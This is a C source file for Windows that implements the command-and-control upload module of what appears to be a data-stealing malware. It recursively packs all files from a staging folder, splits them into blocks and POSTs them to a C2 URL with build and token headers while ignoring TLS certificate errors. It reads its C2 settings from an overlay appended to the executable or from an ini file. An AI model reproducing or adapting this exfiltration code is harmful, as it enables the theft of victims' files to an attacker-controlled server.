#include "c2.h"

#include <stdio.h>
#include <string.h>
#include <windows.h>
#include <winhttp.h>

#include "util.h"

#pragma comment(lib, "winhttp.lib")

#define BLOCK_SIZE (1024 * 1024)
#define MAX_BLOB   (64ull * 1024 * 1024)

typedef struct {
    unsigned char *data;
    size_t len;
    size_t cap;
} blob;

static int blob_put(blob *b, const void *p, size_t n) {
    if (b->len + n > b->cap) {
        size_t cap = b->cap ? b->cap : 1 << 20;
        while (cap < b->len + n) cap *= 2;
        unsigned char *q = (unsigned char *)realloc(b->data, cap);
        if (!q) return 0;
        b->data = q;
        b->cap = cap;
    }
    memcpy(b->data + b->len, p, n);
    b->len += n;
    return 1;
}

/* header: u16 path_len | u64 size | path | payload */
static void pack_dir(blob *b, const char *root, const char *rel) {
    char dir[MAX_PATH], pattern[MAX_PATH];
    util_join(dir, sizeof dir, root, rel);
    snprintf(pattern, sizeof pattern, "%s\\*", dir);
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0) continue;
        char child[MAX_PATH];
        snprintf(child, sizeof child, "%s\\%s", rel[0] ? rel : "", fd.cFileName);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            pack_dir(b, root, child);
            continue;
        }
        if (b->len > MAX_BLOB) break;
        char full[MAX_PATH];
        util_join(full, sizeof full, root, child);
        unsigned char *data = NULL;
        size_t len = 0;
        if (!util_read_file(full, &data, &len) || len == 0) { free(data); continue; }
        unsigned short nlen = (unsigned short)strlen(child);
        unsigned long long sz = (unsigned long long)len;
        blob_put(b, &nlen, sizeof nlen);
        blob_put(b, &sz, sizeof sz);
        blob_put(b, child, nlen);
        blob_put(b, data, len);
        free(data);
    } while (FindNextFileA(h, &fd));
    FindClose(h);
}

static int post_block(const c2_config *cfg, const unsigned char *data, size_t len,
                      unsigned index, unsigned total, char *err, size_t errn) {
    wchar_t wurl[512];
    MultiByteToWideChar(CP_UTF8, 0, cfg->url, -1, wurl, 512);

    URL_COMPONENTS uc = {0};
    uc.dwStructSize = sizeof uc;
    uc.dwHostNameLength = (DWORD)-1;
    uc.dwUrlPathLength = (DWORD)-1;
    if (!WinHttpCrackUrl(wurl, 0, 0, &uc)) {
        snprintf(err, errn, "bad url: %s", cfg->url);
        return 0;
    }
    wchar_t host[256] = {0}, path[512] = {0};
    wcsncpy_s(host, 256, uc.lpszHostName, uc.dwHostNameLength);
    wcsncpy_s(path, 512, uc.lpszUrlPath, uc.dwUrlPathLength);

    HINTERNET ses = WinHttpOpen(L"reconstructed/1.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET con = ses ? WinHttpConnect(ses, host, uc.nPort, 0) : NULL;
    DWORD flags = uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET req = con ? WinHttpOpenRequest(con, L"POST", path, NULL, WINHTTP_NO_REFERER,
                                             WINHTTP_DEFAULT_ACCEPT_TYPES, flags) : NULL;
    if (!req) {
        snprintf(err, errn, "connect failed");
        if (con) WinHttpCloseHandle(con);
        if (ses) WinHttpCloseHandle(ses);
        return 0;
    }
    DWORD ignore = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
    WinHttpSetOption(req, WINHTTP_OPTION_SECURITY_FLAGS, &ignore, sizeof ignore);

    wchar_t headers[512];
    swprintf(headers, 512, L"Content-Type: application/octet-stream\r\n"
                           L"X-Build: %hs\r\nX-Token: %hs\r\nX-Block: %u/%u\r\n",
             cfg->build, cfg->token, index, total);

    int ok = 0;
    if (WinHttpSendRequest(req, headers, (DWORD)-1L, (LPVOID)data, (DWORD)len, (DWORD)len, 0) &&
        WinHttpReceiveResponse(req, NULL)) {
        char ack[256] = {0};
        DWORD got = 0;
        WinHttpReadData(req, ack, sizeof ack - 1, &got);
        ack[got] = 0;
        ok = strstr(ack, "ok") != NULL || strstr(ack, "received") != NULL;
        if (!ok) snprintf(err, errn, "block %u rejected: %s", index, ack);
    } else {
        snprintf(err, errn, "block %u transport error %lu", index, GetLastError());
    }
    WinHttpCloseHandle(req);
    WinHttpCloseHandle(con);
    WinHttpCloseHandle(ses);
    return ok;
}

int c2_send(const c2_config *cfg, const char *staging, char *err, size_t errn) {
    if (!cfg->url[0]) { snprintf(err, errn, "no c2 url"); return 0; }
    blob b = {0};
    pack_dir(&b, staging, "");
    if (!b.len) { free(b.data); snprintf(err, errn, "nothing to send"); return 0; }

    unsigned total = (unsigned)((b.len + BLOCK_SIZE - 1) / BLOCK_SIZE);
    for (unsigned i = 0; i < total; ++i) {
        size_t off = (size_t)i * BLOCK_SIZE;
        size_t n = b.len - off < BLOCK_SIZE ? b.len - off : BLOCK_SIZE;
        if (!post_block(cfg, b.data + off, n, i + 1, total, err, errn)) {
            free(b.data);
            return 0;
        }
    }
    free(b.data);
    return 1;
}

/* ---- config: appended overlay, else ini ---- */

typedef struct {
    char url[256];
    char build[64];
    char token[64];
} disk_cfg;

static int read_overlay(const char *exe, c2_config *out) {
    FILE *f = fopen(exe, "rb");
    if (!f) return 0;
    if (fseek(f, 0, SEEK_END) != 0) { fclose(f); return 0; }
    long size = ftell(f);
    if (size < 12) { fclose(f); return 0; }
    /* tail: u32 len | payload | magic[4] */
    fseek(f, -8, SEEK_END);
    unsigned int len = 0;
    char magic[4] = {0};
    if (fread(&len, 4, 1, f) != 1 || fread(magic, 4, 1, f) != 1) { fclose(f); return 0; }
    if (memcmp(magic, C2_MAGIC, C2_MAGIC_LEN) != 0 || len > 4096 || (long)len + 8 > size) {
        fclose(f);
        return 0;
    }
    fseek(f, -(long)(len + 8), SEEK_END);
    disk_cfg cfg;
    memset(&cfg, 0, sizeof cfg);
    size_t got = fread(&cfg, 1, sizeof cfg < len ? sizeof cfg : len, f);
    fclose(f);
    if (!got) return 0;
    snprintf(out->url, sizeof out->url, "%s", cfg.url);
    snprintf(out->build, sizeof out->build, "%s", cfg.build);
    snprintf(out->token, sizeof out->token, "%s", cfg.token);
    return out->url[0] != 0;
}

static int read_ini(const char *ini, c2_config *out) {
    unsigned char *raw = NULL;
    size_t len = 0;
    if (!util_read_file(ini, &raw, &len)) return 0;
    raw[len] = 0;
    char *line = strtok((char *)raw, "\r\n");
    int in = 0;
    while (line) {
        if (line[0] == '[') in = _stricmp(line, "[c2]") == 0;
        else if (in) {
            char *eq = strchr(line, '=');
            if (eq) {
                *eq = 0;
                const char *v = eq + 1;
                while (*v == ' ') ++v;
                if (_stricmp(line, "url") == 0) snprintf(out->url, sizeof out->url, "%s", v);
                else if (_stricmp(line, "build") == 0) snprintf(out->build, sizeof out->build, "%s", v);
                else if (_stricmp(line, "token") == 0) snprintf(out->token, sizeof out->token, "%s", v);
            }
        }
        line = strtok(NULL, "\r\n");
    }
    free(raw);
    return out->url[0] != 0;
}

int c2_load(const char *exe_path, const char *ini_path, c2_config *out) {
    memset(out, 0, sizeof *out);
    if (read_overlay(exe_path, out)) return 1;
    return read_ini(ini_path, out);
}
